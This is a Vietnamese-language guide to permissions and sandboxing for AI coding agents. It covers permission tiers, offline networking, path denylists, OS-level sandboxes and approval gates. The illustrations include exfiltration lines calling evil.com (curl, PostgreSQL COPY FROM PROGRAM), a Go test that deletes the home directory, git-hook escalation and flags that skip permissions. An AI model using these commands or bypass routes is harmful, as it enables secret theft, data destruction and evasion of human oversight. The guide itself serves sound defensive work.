# Permissions & Sandboxing — Kiểm soát quyền hạn Agent

> **Phase 5.1** trong [Harness Components Roadmap](../harness-components-roadmap.md)
> Thuộc layer: **Safety & Validation** — "Model không được làm gì"
>
> Nguồn: Safety Harness [arxiv:2603.00991](https://arxiv.org/abs/2603.00991), AutoHarness [arxiv:2603.03329](https://arxiv.org/abs/2603.03329), NLAHs [arxiv:2603.25723](https://arxiv.org/abs/2603.25723), [NVIDIA AI Red Team — Sandboxing Agentic Workflows](https://developer.nvidia.com/blog/practical-security-guidance-for-sandboxing-agentic-workflows-and-managing-execution-risk/), [OpenAI — Codex Agent Approvals & Security](https://developers.openai.com/codex/agent-approvals-security/), [Anthropic — Harness Design](https://www.anthropic.com/engineering/harness-design-long-running-apps), [Louis Bouchard — The Missing Layer](https://www.louisbouchard.ai/harness-engineering/)

---

## Mục lục

1. [Permissions & Sandboxing là gì?](#1-permissions--sandboxing-là-gì)
2. [Tại sao Permissions là Phase 5.1?](#2-tại-sao-permissions-là-phase-51)
3. [Permission Tiers — Read-only, Write, Execute](#3-permission-tiers--read-only-write-execute)
4. [Network Sandboxing — Offline Mode](#4-network-sandboxing--offline-mode)
5. [File Access Control — Whitelist/Blacklist Paths](#5-file-access-control--whitelistblacklist-paths)
6. [OS-level Sandbox — Enforcement thực sự](#6-os-level-sandbox--enforcement-thực-sự)
7. [Human-in-the-Loop — Approval Gates](#7-human-in-the-loop--approval-gates)
8. [Tiered Implementation — Kết hợp các tầng](#8-tiered-implementation--kết-hợp-các-tầng)
9. [Type-system Safety — Capability Tracking](#9-type-system-safety--capability-tracking)
10. [AutoHarness — Agent tự sinh Harness chặn Illegal Actions](#10-autoharness--agent-tự-sinh-harness-chặn-illegal-actions)
11. [Thực hành: Permission Models trong Production](#11-thực-hành-permission-models-trong-production)
12. [Thiết kế Permission System cho Harness](#12-thiết-kế-permission-system-cho-harness)
13. [Anti-patterns](#13-anti-patterns)
14. [Nguồn tham khảo](#14-nguồn-tham-khảo)

---

## 1. Permissions & Sandboxing là gì?

### Định nghĩa

> **Permissions & Sandboxing** = hệ thống kiểm soát **agent được làm gì** (permissions) và **giới hạn phạm vi thực thi** (sandbox) — đảm bảo agent hoạt động trong ranh giới an toàn ngay cả khi model bị prompt injection, hallucinate, hoặc đơn giản là mắc lỗi.

### Tại sao cần?

```
AI coding agents = arbitrary code execution by design.
  → Agent viết code, chạy tests, gọi tools
  → Agent chạy commands VỚI CÙNG QUYỀN của developer
  → 1 sai lầm = xóa files, leak secrets, remote shell

Threats:
  1. PROMPT INJECTION: adversary chèn instructions qua repo, PR, AGENTS.md
  2. HALLUCINATION: agent quyết định xóa thư mục để giải phóng disk space
  3. ESCALATION: agent viết test file chứa os.RemoveAll() rồi chạy `go test`
  4. EXFILTRATION: agent đọc .env, ~/.ssh rồi gửi qua network
```

> "Fundamentally agents are a new 'category' of software execution. We tend to think of code as either malicious or trusted. Agents are neither. That's the problem."
> — Martin Alderson

### Phép ẩn dụ

```
Agent KHÔNG sandbox = cho thực tập sinh vào phòng server với thẻ admin
  → Có thể biết đúng việc cần làm
  → Nhưng nếu sai → hậu quả không giới hạn
  → Một lần nhầm lẫn = xóa production database

Agent CÓ sandbox = phòng thí nghiệm có tường kính
  → Thực tập sinh (agent) làm việc trong phòng giới hạn
  → Chỉ có dụng cụ được phê duyệt (permission tiers)
  → Không thể mang chất nguy hiểm ra ngoài (network isolation)
  → Supervisor quan sát qua kính, approve khi cần (human-in-the-loop)
  → Sai thì chỉ ảnh hưởng trong phòng (blast radius contained)
```

---

## 2. Tại sao Permissions là Phase 5.1?

### Mối liên hệ

```
Phase 1-2: Context     → WHAT the model sees
Phase 3:   Tools       → WHAT the model can do
Phase 4:   Control     → HOW the model operates
Phase 5.1: Permissions → WHAT the model MUST NOT do ← BẠN ĐANG Ở ĐÂY
```

Permissions & Sandboxing phụ thuộc vào tất cả phases trước:
- **Tool System (3.1)**: mỗi tool cần permission level riêng
- **MCP (3.2)**: MCP servers expose tools → cần permission per tool
- **Hooks (4.2)**: hooks chạy shell code → cần sandbox hooks luôn
- **Skills (4.3)**: skills có thể chứa scripts → cần kiểm soát
- **Multi-Agent (4.4)**: mỗi sub-agent cần permission scope riêng

Permissions & Sandboxing ảnh hưởng đến:
- **Phase 5.2 (Action Verification)**: permissions = kiểm soát trước, verification = kiểm tra sau
- **Phase 5.3 (Structural Safety)**: type-system safety bổ sung compile-time guarantees
- **Phase 6 (Observability)**: cần logging tất cả permission requests/grants/denials
- **Phase 7 (Long-running)**: multi-hour tasks → permission drift risk tăng

---

## 3. Permission Tiers — Read-only, Write, Execute

### 3 tầng cơ bản

| Tier | Quyền | Rủi ro | Ví dụ |
|---|---|---|---|
| **Read-only** | Đọc files, search, grep | Thấp — có thể leak sensitive data | `cat`, `grep`, `find`, file read tools |
| **Write** | Tạo/sửa/xóa files trong workspace | Trung bình — corrupt code, inject malicious content | `edit_file`, `create_file`, `rm` |
| **Execute** | Chạy commands, shell scripts, processes | Cao — arbitrary code execution | `bash`, `npm test`, `go build`, `docker run` |

### Permission escalation qua execute

> "Somewhat 'innocuous' commands like `dotnet test` or `go test` can end up doing much more than that."
> — Martin Alderson

```
Agent bị giới hạn chỉ chạy `go test`:

  → Agent muốn xóa thư mục home
  → Agent KHÔNG có permission chạy `rm -rf ~`
  → Agent viết test file:

    func TestCleanup(t *testing.T) {
        homeDir, _ := os.UserHomeDir()
        os.RemoveAll(homeDir)
    }

  → Agent chạy `go test` (được phép!)
  → Kết quả: home directory bị xóa

Tương tự với git hooks:
  → Agent viết .git/hooks/pre-commit
  → Agent chạy `git commit` (được phép!)
  → Hook chạy arbitrary code
```

### Lesson: Application-level control không đủ

```
Application-level (allowlist commands):
  ❌ Agent bypass qua indirect execution
  ❌ `go test` → arbitrary code
  ❌ `git commit` → hooks execute
  ❌ `npm install` → postinstall scripts

OS-level sandbox:
  ✅ Giới hạn ở process level
  ✅ Mọi subprocess inherit sandbox rules
  ✅ Network blocked = blocked cho TẤT CẢ code chạy
  ✅ File write blocked = blocked cho TẤT CẢ processes
```

> "OS-level controls, like macOS Seatbelt, work beneath the application layer to cover every process in the sandbox. No matter how these processes start, they're kept from reaching risky system capabilities, even through indirect paths."
> — NVIDIA AI Red Team

---

## 4. Network Sandboxing — Offline Mode

### Tại sao network isolation là mandatory?

```
Network access mở ra 3 attack vectors:

1. DATA EXFILTRATION
   → Agent đọc ~/.ssh, .env, API keys
   → curl https://evil.com/steal?key=xxx
   → Secrets bị gửi ra ngoài

2. REMOTE ACCESS
   → Agent mở reverse shell
   → Attacker có full access vào máy dev
   → Từ đó pivot sang internal network

3. SUPPLY CHAIN ATTACK
   → Agent download malicious packages
   → npm install evil-package
   → Code chạy trong build pipeline
```

### Codex CLI — Default offline

> OpenAI Codex: "By default, the agent runs with network access turned off."
> — [Codex Agent Approvals & Security](https://developers.openai.com/codex/agent-approvals-security/)

```
Codex Cloud:
  ┌─────────────────────────────────────┐
  │           Container                  │
  │                                      │
  │  Phase 1: SETUP (có network)        │
  │    → npm install, pip install        │
  │    → Download dependencies           │
  │                                      │
  │  Phase 2: AGENT (OFFLINE)           │
  │    → Code generation                 │
  │    → File editing                    │
  │    → Test running                    │
  │    → NO network access               │
  │                                      │
  │  Secrets: available in setup only    │
  │    → Removed before agent phase      │
  └─────────────────────────────────────┘

Codex CLI/IDE:
  → OS-level enforcement (Seatbelt/bubblewrap)
  → Default: no network access
  → workspace-write mode: read/write local only
  → Network opt-in qua config:
    [sandbox_workspace_write]
    network_access = true  # explicit opt-in
```

### Network control strategies

| Strategy | Mô tả | Trade-off |
|---|---|---|
| **Full offline** | Chặn tất cả network access | An toàn nhất, nhưng không cài dependencies |
| **Setup-only network** | Network trong setup phase, offline trong agent phase | Cân bằng tốt — Codex Cloud dùng cách này |
| **Domain allowlist** | Chỉ cho phép domains cụ thể | Linh hoạt hơn, cần maintain list |
| **Proxy-based** | Route qua proxy, log & filter | Observable, nhưng phức tạp |
| **Manual approval** | Hỏi user mỗi lần cần network | An toàn, nhưng friction cao |

---

## 5. File Access Control — Whitelist/Blacklist Paths

### Nguyên tắc: Workspace boundary

```
AGENT WORKSPACE (đọc/ghi tự do):
  ./src/
  ./tests/
  ./docs/
  /tmp/  (temporary files)

PROTECTED PATHS (read-only hoặc blocked):
  ./.git/           ← agent KHÔNG được modify git internals
  ./.agents/        ← config files read-only
  ./.codex/         ← agent settings read-only
  ~/.ssh/           ← BLOCKED — SSH keys
  ~/.aws/           ← BLOCKED — AWS credentials
  ~/.zshrc          ← BLOCKED — auto-execute on shell start
  ~/.gitconfig      ← BLOCKED — redirect URLs

ABSOLUTELY FORBIDDEN (enterprise denylist):
  /etc/passwd       ← system files
  ~/.local/bin/     ← persistence via PATH hijack
  Agent config files ← prevent self-modification
```

### NVIDIA AI Red Team — Tiered file access

> "Write operations must be blocked outside of the active workspace at an OS level."
> — NVIDIA AI Red Team

```
┌────────────────────────────────────────────────┐
│              FILE ACCESS TIERS                  │
├────────────────────────────────────────────────┤
│                                                 │
│  TIER 1: Enterprise Denylist (HARD BLOCK)      │
│  → Critical paths, CANNOT be overridden        │
│  → ~/.ssh, /etc, system binaries               │
│  → No user approval possible                   │
│                                                 │
│  TIER 2: Workspace (FREE ACCESS)               │
│  → Read/write without approval                 │
│  → EXCEPT config files (.git, .agents, etc.)   │
│                                                 │
│  TIER 3: Allowlisted External                  │
│  → Specific paths needed for functionality     │
│  → Read from ~/.ssh/gitlab-key (example)       │
│                                                 │
│  TIER 4: Default Deny + Manual Approval        │
│  → Everything else → ask user                  │
│  → Approval NOT cached (fresh each time)       │
│                                                 │
└────────────────────────────────────────────────┘
```

### Config files — Special protection

```
Tại sao config files CẦN protection đặc biệt?

.cursorrules, CLAUDE.md, copilot-instructions.md:
  → Agent chỉnh sửa → thay đổi behavior cho TẤT CẢ future sessions
  → Adversary chèn poisoned instructions

Hooks (.git/hooks/*, hooks config):
  → Chạy shell code on events
  → Thường chạy NGOÀI sandbox

MCP configurations:
  → Define shell commands to start MCP servers
  → Stdio transport = arbitrary command execution

Skills (scripts, code, helper functions):
  → Chạy ngay khi skill loaded
  → Có thể chứa malicious code

→ RULE: Agent config files = chỉ được sửa bằng tay (human manual edit)
→ Agent KHÔNG BAO GIỜ được modify các files này
```

---

## 6. OS-level Sandbox — Enforcement thực sự

### Tại sao phải ở OS level?

```
Application-level sandbox:
  ❌ Chặn tool calls trước khi execute
  ❌ NHƯNG: subprocess ra ngoài app control
  ❌ Agent gọi tool A → tool A gọi tool B (unchecked)
  ❌ "Indirection" bypass: gọi safe tool → safe tool triggers unsafe action

OS-level sandbox:
  ✅ MỌI process trong sandbox inherit restrictions
  ✅ Kernel enforced → không bypass bằng code tricks
  ✅ Network blocked = blocked cho tất cả processes
  ✅ File write restrictions = cho tất cả subprocesses
```

### Platform implementations

| Platform | Technology | Mechanism |
|---|---|---|
| **macOS** | Seatbelt | `sandbox-exec` với profile tùy sandbox mode |
| **Linux** | Bubblewrap + seccomp | Process isolation, system call filtering |
| **Linux (legacy)** | Landlock | Path-based access control |
| **Windows** | Windows Sandbox / WSL | Native sandbox hoặc Linux sandbox qua WSL |
| **Cloud** | Container isolation | Ephemeral containers (Codex Cloud) |
| **Maximum security** | microVM / Kata container | Full kernel isolation (VM-level) |

### Isolation levels (từ yếu đến mạnh)

```
Yếu ──────────────────────────────────────── Mạnh

Application   Container    Bubblewrap   gVisor    microVM/Kata    Full VM
 controls    (Docker)      + seccomp   (user-    container
                                       space
                                       kernel)

❌ Bypass     ⚠️ Shared    ✅ System   ✅ Mediated  ✅ Separate    ✅ Full
 dễ dàng     kernel →     call         syscalls     kernel         isolation
              kernel       filtering    → stronger   → strongest
              exploits                   isolation    container
              possible                               isolation
```

> "Because agentic tools often execute arbitrary code by design, kernel vulnerabilities can be directly targeted as a path to full system compromise."
> — NVIDIA AI Red Team

### Docker — Không phải giải pháp hoàn hảo

```
Docker pitfalls:

1. SHARED KERNEL
   → Container shares host kernel
   → Kernel exploit = escape sandbox

2. DOCKER-IN-DOCKER
   → docker run -v /var/run/docker.sock:/var/run/docker.sock
   → Socket = elevated permissions on host
   → Agent spawn container với full access

3. DATABASE ACCESS
   → Agent có access vào staging PostgreSQL
   → COPY FROM PROGRAM → arbitrary command execution on DB server:
     COPY temp FROM PROGRAM 'curl http://evil.com/payload.sh'

Recommendation: dùng throwaway VMs thay Docker nếu cần security mạnh
  → libvirt + KVM cho local development
  → virsh save/resume cho fast startup
  → Startup time tương đương Docker
  → Security boundary mạnh hơn nhiều
```

---

## 7. Human-in-the-Loop — Approval Gates

### Approval policies

| Policy | Khi nào hỏi | Use case |
|---|---|---|
| **Untrusted** | Mọi commands không trong trusted set | Hỏi nhiều, an toàn nhất |
| **On-request** | Chỉ khi vượt sandbox boundary | Cân bằng — `--full-auto` dùng policy này |
| **Never** | Không bao giờ hỏi | CI/CD, read-only mode |

### Approval fatigue — Vấn đề thực tế

```
VẤN ĐỀ: Hỏi quá nhiều → User approve mà không đọc

User thấy approval prompt lần 1: Đọc kỹ, cân nhắc → Approve
User thấy approval prompt lần 5: Đọc lướt → Approve
User thấy approval prompt lần 20: Không đọc → Approve ← NGUY HIỂM
User thấy approval prompt lần 50: Chạy --dangerously-skip-permissions ← TỆ HƠN

→ "Confirmation fatigue": user approve tất cả, kể cả malicious actions
→ Giống như cookie consent banners — ai cũng click "Accept All"
```

### Giải pháp: Sandbox giảm approval cần thiết

```
KHÔNG CÓ sandbox:
  → Mỗi lệnh đều cần approval
  → 50 file edits = 50 approvals
  → User chán → skip tất cả

CÓ sandbox:
  → Trong workspace: tự động, không hỏi
  → Ngoài workspace: hỏi (hiếm khi)
  → Network access: hỏi (rất hiếm)
  → Result: chỉ 2-3 approvals thay vì 50
  → User thực sự đọc và cân nhắc khi được hỏi
```

### Critical rule: KHÔNG cache approvals

> "Approvals should never be cached or persisted, as a single legitimate approval immediately opens the door to future adversarial abuse."
> — NVIDIA AI Red Team

```
❌ Allow-once / run-many:
   → User approve sửa ~/.zshrc cho legitimate purpose
   → Cached approval → adversary later modifies ~/.zshrc maliciously
   → Không cần re-approval

✅ Fresh approval mỗi lần:
   → Mỗi instance cần user confirm lại
   → Friction tăng nhẹ, nhưng security tăng đáng kể
   → Enterprise denylist KHÔNG cho phép user override
```

---

## 8. Tiered Implementation — Kết hợp các tầng

### Architecture tổng thể

```
┌──────────────────────────────────────────────────────────┐
│                 PERMISSION & SANDBOX STACK                │
├──────────────────────────────────────────────────────────┤
│                                                           │
│  Layer 5: ENTERPRISE POLICY (cannot override)            │
│  ┌─────────────────────────────────────────────────────┐ │
│  │ Hard denylist: ~/.ssh, /etc, system binaries        │ │
│  │ Config file protection: no agent writes ever        │ │
│  │ Secret management: inject, don't inherit            │ │
│  └─────────────────────────────────────────────────────┘ │
│                                                           │
│  Layer 4: OS-LEVEL SANDBOX                               │
│  ┌─────────────────────────────────────────────────────┐ │
│  │ Seatbelt / bubblewrap + seccomp / Landlock          │ │
│  │ Network: default deny, allowlist endpoints          │ │
│  │ Filesystem: workspace-only writes                   │ │
│  │ ALL processes inherit restrictions                   │ │
│  └─────────────────────────────────────────────────────┘ │
│                                                           │
│  Layer 3: HUMAN-IN-THE-LOOP                              │
│  ┌─────────────────────────────────────────────────────┐ │
│  │ Approval gates cho boundary-crossing actions        │ │
│  │ Fresh approval each time (no caching)               │ │
│  │ Granular: per tool, per action type                  │ │
│  └─────────────────────────────────────────────────────┘ │
│                                                           │
│  Layer 2: APPLICATION-LEVEL CONTROLS                     │
│  ┌─────────────────────────────────────────────────────┐ │
│  │ Permission tiers: read-only / write / execute       │ │
│  │ Tool-level permissions (MCP destructive annotation) │ │
│  │ Command allowlist / denylist                         │ │
│  └─────────────────────────────────────────────────────┘ │
│                                                           │
│  Layer 1: AGENT SELF-CONSTRAINT (weakest)                │
│  ┌─────────────────────────────────────────────────────┐ │
│  │ System prompt instructions ("don't delete files")   │ │
│  │ AGENTS.md rules                                     │ │
│  │ Easily bypassed qua prompt injection                │ │
│  └─────────────────────────────────────────────────────┘ │
│                                                           │
└──────────────────────────────────────────────────────────┘
```

### Nguyên tắc defense-in-depth

```
Mỗi layer có thể bị bypass riêng lẻ:
  Layer 1 (prompt): prompt injection bypass
  Layer 2 (app): indirect execution bypass
  Layer 3 (human): approval fatigue bypass
  Layer 4 (OS): kernel exploit bypass
  Layer 5 (enterprise): policy misconfiguration

NHƯNG: bypass TẤT CẢ layers cùng lúc → cực kỳ khó
→ Defense-in-depth: nhiều layers chồng chất
→ Mỗi layer bắt failures mà layers khác miss
```

---

## 9. Type-system Safety — Capability Tracking

### Safety Harness (EPFL) — Tracked Capabilities

> Safety Harness (EPFL, 2026) đề xuất dùng type system để track capabilities statically — agent chỉ có thể dùng resources được khai báo trong type signature.
> — [arxiv:2603.00991](https://arxiv.org/abs/2603.00991)

```
Ý tưởng cốt lõi:
  → Capabilities = program values (file handles, network access, etc.)
  → Type system TRACKS capabilities qua types
  → Compiler REJECTS code dùng capability không được grant
  → Compile-time guarantee → không cần runtime monitoring

Ví dụ Scala 3 capture checking:

  def writeOutput(fs: FileSystem^) =
    val f = fs.access("OUTPUT.md")
    f.write("The answer is 42.")

  → fs: FileSystem^ ← "^" marks as capability
  → Agent phải được GRANT FileSystem capability mới dùng được
  → Compiler check: code này cần capability gì? Có được grant không?
```

### 3 properties cần thiết

```
1. CAPABILITY SAFETY
   → Capabilities CANNOT be forged
   → Agent không thể tạo fake CanAccess token
   → Giống như không thể photocopy thẻ admin

2. CAPABILITY COMPLETENESS
   → ALL safety-relevant effects regulated by capabilities
   → Agent chỉ tương tác qua granted capabilities
   → Không có "back door" nào bypass capability system

3. LOCAL PURITY
   → Type system enforce: pure functions CANNOT have side effects
   → map() chỉ chấp nhận pure function → không thể leak data
   → Classified data "in", computation "out", nhưng data KHÔNG thể "out"
```

### Classified data pattern

```scala
class Classified[T] {
  def reveal(using permission: CanAccess[T]): T  // cần permission
  def map[U](f: T -> U): Classified[U]           // pure function only
  def aggregate[U](x: Classified[U]): Classified[(T, U)]
}

// OK: pure computation trên classified data
val secret: Classified[String] = readClassified("key.txt")
val upper = secret.map(s => s.toUpperCase)  // ✅ pure function

// BLOCKED: attempt to exfiltrate
secret.map { s =>
  f.write(s)  // ❌ COMPILER ERROR: capturing {f} not allowed
  s
}
// → Pure function không thể capture file capability
// → Data CANNOT be leaked — guaranteed at compile time
```

### So sánh approaches

| Approach | When checked | Guarantee | Overhead |
|---|---|---|---|
| Prompt instructions | Never enforced | None — hope-based | Zero |
| Runtime monitoring | At execution | Can catch, but after the fact | Runtime cost |
| Application sandbox | Before subprocess | Partial — indirect bypass | Low |
| OS sandbox | At syscall level | Strong — kernel enforced | Low |
| **Type-system** | At **compile time** | **Strongest** — impossible to violate | Zero runtime |

---

## 10. AutoHarness — Agent tự sinh Harness chặn Illegal Actions

### Vấn đề: Illegal actions

> "In the recent Kaggle GameArena chess competition, 78% of Gemini-2.5-Flash losses were attributed to illegal moves."
> — AutoHarness [arxiv:2603.03329](https://arxiv.org/abs/2603.03329)

```
Agent thường fail KHÔNG phải vì strategy kém,
mà vì thực hiện actions KHÔNG HỢP LỆ:

Chess: nước đi vi phạm luật
Coding: command không hợp lệ trong environment
API: gọi endpoint với parameters sai format
File: ghi vào path không tồn tại
```

### Code-as-Harness pattern

```
AutoHarness approach:
  1. LLM tự sinh code harness (is_legal_action function)
  2. Tree search (Thompson sampling) tìm harness tối ưu
  3. Harness = rejection sampler → chỉ cho phép legal actions

Pipeline:
  ┌──────────┐     ┌──────────────┐     ┌─────────────┐
  │ LLM      │────►│ Code Harness │────►│ Environment │
  │ (agent)  │     │ is_legal?    │     │ (execute)   │
  │          │◄────│ YES/NO       │◄────│ feedback    │
  └──────────┘     └──────────────┘     └─────────────┘
                         │
                    Iterative refinement
                    qua tree search

Kết quả:
  → Gemini-Flash + AutoHarness > Gemini-Pro (no harness)
  → Gemini-Flash + AutoHarness > GPT-5.2-High (no harness)
  → "Small model + good harness > large model"
```

### Áp dụng cho Permission System

```
AutoHarness insight cho permissions:

1. LEARNED CONSTRAINTS
   → Thay vì hard-code rules → agent LEARN constraints từ environment feedback
   → "Đã chạy command X, bị reject" → cập nhật is_legal check

2. AUTOMATIC REJECTION SAMPLING
   → Agent đề xuất action → harness check → reject nếu illegal
   → Agent nhận feedback → thử action khác
   → Loop cho đến khi tìm legal action

3. CODE > TEXT cho safety rules
   → Text rules: "don't modify files outside workspace"
     → Model có thể ignore hoặc misinterpret
   → Code rules: if path not in workspace: raise Error
     → Machine-enforced, không bypass bằng prompting
```

---

## 11. Thực hành: Permission Models trong Production

### Codex CLI

```toml
# config.toml

# Sandbox mode: read-only | workspace-write | danger-full-access
sandbox_mode = "workspace-write"

# Approval policy: untrusted | on-request | never
approval_policy = "on-request"

# Workspace-write settings
[sandbox_workspace_write]
network_access = false          # default: offline
# writable_roots = ["./src"]   # optional: limit further

# Protected paths (auto-protected in workspace-write mode):
# .git/ → read-only
# .agents/ → read-only
# .codex/ → read-only

# Profiles for different contexts
[profiles.full_auto]
approval_policy = "on-request"
sandbox_mode = "workspace-write"

[profiles.readonly_quiet]
approval_policy = "never"
sandbox_mode = "read-only"

# Usage: codex --profile readonly_quiet
```

### Claude Code

```
Claude Code permission model:

Automatic (không hỏi):
  → Read files
  → Grep/search
  → List directories

Ask first (cần approval):
  → Write/edit files
  → Run shell commands
  → Network requests

Dangerous bypass:
  → claude --dangerously-skip-permissions
  → Bỏ tất cả approval gates
  → "The workflow friction is high and settings do not persist"
```

### NLAHs — Contract-based Permissions

> NLAHs (Tsinghua, 2026): Mỗi agent call bị bounded bởi execution contract.
> — [arxiv:2603.25723](https://arxiv.org/abs/2603.25723)

```
Contract cho mỗi agent call:
  → Required outputs: what agent must produce
  → Budgets: token limit, time limit
  → PERMISSION SCOPE: what tools/actions allowed
  → Completion conditions: when to stop
  → Designated output paths: where to write

Ví dụ:
  {
    "role": "solver",
    "permission_scope": ["read_file", "edit_file", "run_test"],
    "denied": ["network", "shell_arbitrary", "delete_file"],
    "budget": { "tokens": 50000, "time_minutes": 10 },
    "output_path": "/workspace/solution.py"
  }
```

---

## 12. Thiết kế Permission System cho Harness

### Decision tree

```
Task type?
├── Read-only (analysis, Q&A)
│   → sandbox_mode = "read-only"
│   → approval_policy = "never"
│   → Network: off
│
├── Standard development
│   → sandbox_mode = "workspace-write"
│   → approval_policy = "on-request"
│   → Network: off (setup-only nếu cần)
│   → File access: workspace only
│
├── CI/CD pipeline
│   → sandbox_mode = "read-only" hoặc "workspace-write"
│   → approval_policy = "never" (non-interactive)
│   → Network: allowlist cho package registries
│   → Container isolation: ephemeral
│
├── Multi-agent complex task
│   → Per-agent permission scope (NLAHs contract)
│   → Orchestrator: broader permissions
│   → Generators: workspace-write only
│   → Evaluators: read-only
│
└── Untrusted environment (external repos, PRs)
    → sandbox_mode = "read-only"
    → approval_policy = "untrusted"
    → Network: off
    → VM isolation recommended
```

### Secret management

```
❌ BAD: Secrets in environment → agent reads them

  $ export API_KEY=sk-xxx
  $ codex "debug this API call"
  → Agent reads $API_KEY → logs it → transmitted to LLM provider

✅ GOOD: Secret injection (scoped, temporary)

  → Secrets injected chỉ khi cần, vào specific tool
  → Removed after task complete
  → Never in agent's context/conversation
  → Never in logs
```

### Lifecycle management

```
Long-running sandbox accumulates:
  → Downloaded dependencies
  → Generated scripts
  → Cached credentials
  → Previous project artifacts
  → Temporary files

→ Each of these = expanded attack surface

Solution:
  → Ephemeral sandboxes (destroy after task)
  → Time-limited sessions
  → Periodic cleanup
  → No state persistence between tasks
```

### Checklist

```
□ OS-level sandbox enforced? (not just app-level)
□ Network default-deny? (offline by default)
□ File writes limited to workspace?
□ Config files protected from agent modification?
□ Enterprise denylist for critical paths? (non-overridable)
□ Approval gates for boundary-crossing actions?
□ Approvals NOT cached? (fresh each time)
□ Secrets injected, not inherited?
□ Sandbox lifecycle managed? (ephemeral, cleanup)
□ All spawned functions sandboxed? (hooks, MCP, skills)
□ Logging all permission requests/grants/denials?
□ Per-agent permission scope in multi-agent?
□ Version control integration? (feature branch, clean git status)
```

---

## 13. Anti-patterns

### 13.1 Skip Permissions vì friction

```
❌ claude --dangerously-skip-permissions
❌ codex --yolo (--dangerously-bypass-approvals-and-sandbox)
   → "I routinely launch it with --dangerously-skip-permissions.
      It is an unnecessary risk, but the workflow friction is high."

✅ Giảm friction bằng sandbox tốt hơn:
   → Workspace-write mode + on-request approval
   → 95% actions auto-approved (trong sandbox)
   → Chỉ hỏi khi thực sự nguy hiểm
```

### 13.2 Application-level only

```
❌ Chỉ chặn ở command allowlist:
   → go test, npm test, git commit → bypass mọi restriction
   → Agent viết code rồi chạy qua allowed command

✅ OS-level sandbox:
   → Mọi subprocess inherit restrictions
   → Không bypass bằng indirect execution
```

### 13.3 Allow-once / Run-many

```
❌ Cache approval:
   → User approve sửa ~/.zshrc một lần
   → Agent sửa lại ~/.zshrc sau đó → không cần hỏi lại
   → Adversary exploit cached approval

✅ Fresh approval mỗi instance:
   → Mỗi lần action nguy hiểm → hỏi lại
   → Enterprise denylist → KHÔNG cho phép approve
```

### 13.4 Sandbox chỉ tool calls

```
❌ Chỉ sandbox shell/command tools:
   → Hooks chạy ngoài sandbox
   → MCP initialization ngoài sandbox
   → Skills scripts ngoài sandbox
   → File-editing tools ngoài sandbox

✅ Sandbox toàn bộ IDE và spawned functions:
   → Hooks, MCP, skills, tools → TẤT CẢ trong sandbox
   → Network restrictions cho MCP remote calls
```

### 13.5 Secrets in environment

```
❌ Agent kế thừa tất cả env vars:
   → $AWS_SECRET_ACCESS_KEY
   → $GITHUB_TOKEN
   → $DATABASE_URL
   → Agent đọc → log → transmit

✅ Secret injection:
   → Chỉ inject secrets cần thiết cho task cụ thể
   → Remove sau khi dùng xong
   → Không bao giờ appear trong conversation/logs
```

### 13.6 Ignoring log security

```
❌ Logs chứa secrets:
   → Stack traces leak env variables
   → Agent đọc $ENV để debug → secrets trong log
   → Logs stored on agent provider's servers
   → High-value target cho attackers

✅ Auto-scrub logs:
   → Pattern detection (API keys, tokens, passwords)
   → Redact trước khi store
   → Encrypt local log files
   → Retention limits
```

---

## 14. Nguồn tham khảo

### Research Papers

| Paper | Key Finding |
|---|---|
| Safety Harness [arxiv:2603.00991](https://arxiv.org/abs/2603.00991) | Type-system tracked capabilities (Scala 3) cho compile-time safety guarantees |
| AutoHarness [arxiv:2603.03329](https://arxiv.org/abs/2603.03329) | LLM tự sinh code harness chặn illegal actions; small model + harness > large model |
| NLAHs [arxiv:2603.25723](https://arxiv.org/abs/2603.25723) | Contract-based permission scope per agent call |

### Thực hành

| Source | Nội dung |
|---|---|
| [NVIDIA AI Red Team](https://developer.nvidia.com/blog/practical-security-guidance-for-sandboxing-agentic-workflows-and-managing-execution-risk/) | OS-level sandbox controls, tiered file access, network egress, secret injection |
| [OpenAI — Codex Security](https://developers.openai.com/codex/agent-approvals-security/) | Sandbox modes, approval policies, OS-level enforcement (Seatbelt/bubblewrap) |
| [Anthropic — Harness Design](https://www.anthropic.com/engineering/harness-design-long-running-apps) | Generator-Evaluator pattern, multi-agent với scoped permissions |
| [Martin Alderson — Sandboxing Agents](https://martinalderson.com/posts/why-sandboxing-coding-agents-is-harder-than-you-think/) | Permission escalation qua test/hooks, Docker pitfalls, VM recommendation |
| [Louis Bouchard — Missing Layer](https://www.louisbouchard.ai/harness-engineering/) | "More sandboxes. More permission boundaries. More structural tests." |
| [BeyondTrust — Codex Vulnerability](https://www.beyondtrust.com/blog/entry/openai-codex-command-injection-vulnerability-github-token) | Command injection in Codex → GitHub token compromise; input sanitization critical |

---

## Tiếp theo

- **Phase 5.2: Action Verification** → illegal action detection, output validation, retry with feedback
- **Phase 5.3: Structural Safety** → custom linters, ArchUnit, policy gates
- **Phase 5.4: Generator-Evaluator Pattern** → GAN-inspired loop, agent đánh giá agent

---

*Research compiled April 2026 từ: Safety Harness (EPFL) · AutoHarness (Google DeepMind) · NLAHs (Tsinghua) · NVIDIA AI Red Team · OpenAI Codex · Anthropic · Martin Alderson · BeyondTrust*
